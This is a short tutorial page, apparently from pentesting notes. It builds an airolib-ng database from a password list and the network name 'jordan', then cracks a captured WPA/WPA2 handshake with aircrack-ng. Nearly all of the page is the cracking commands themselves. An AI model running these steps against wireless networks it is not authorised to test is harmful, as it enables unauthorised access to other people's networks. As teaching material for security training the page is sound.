---
description: Build an Airolib database and test a captured WPA/WPA2 handshake.
icon: key
---

# Cracking with Airolib

Airolib-ng stores password candidates and network names in an SQLite database.

### Import password candidates

Import the `passwords.txt` file:

{% code overflow="wrap" %}
```bash
airolib-ng password-airolib --import passwd passwords.txt
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (8).png" alt=""><figcaption></figcaption></figure>

This creates an SQLite database.

<figure><img src="../../../.gitbook/assets/image (9).png" alt=""><figcaption></figcaption></figure>

### Import the network name

Create an ESSID file with the access point name:

{% code overflow="wrap" %}
```bash
echo "jordan" > essid.lst
```
{% endcode %}

Import the ESSID file:

{% code overflow="wrap" %}
```bash
airolib-ng password-airolib --import essid essid.lst
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (10).png" alt=""><figcaption></figcaption></figure>

Check the database status:

{% code overflow="wrap" %}
```bash
airolib-ng password-airolib --stats
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (11).png" alt=""><figcaption></figcaption></figure>

Clean the database before generating the values:

{% code overflow="wrap" %}
```bash
airolib-ng password-airolib --clean all
```
{% endcode %}

### Generate the database

Generate the precomputed values. This takes about 10 minutes.

{% code overflow="wrap" %}
```bash
airolib-ng password-airolib --batch
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (12).png" alt=""><figcaption></figcaption></figure>

### Test the capture

Use Aircrack-ng with the Airolib database:

{% code overflow="wrap" %}
```bash
aircrack-ng -r password-airolib Capture-01.cap
```
{% endcode %}

This takes less than 1.5 seconds.

<figure><img src="../../../.gitbook/assets/image (13).png" alt=""><figcaption></figcaption></figure>
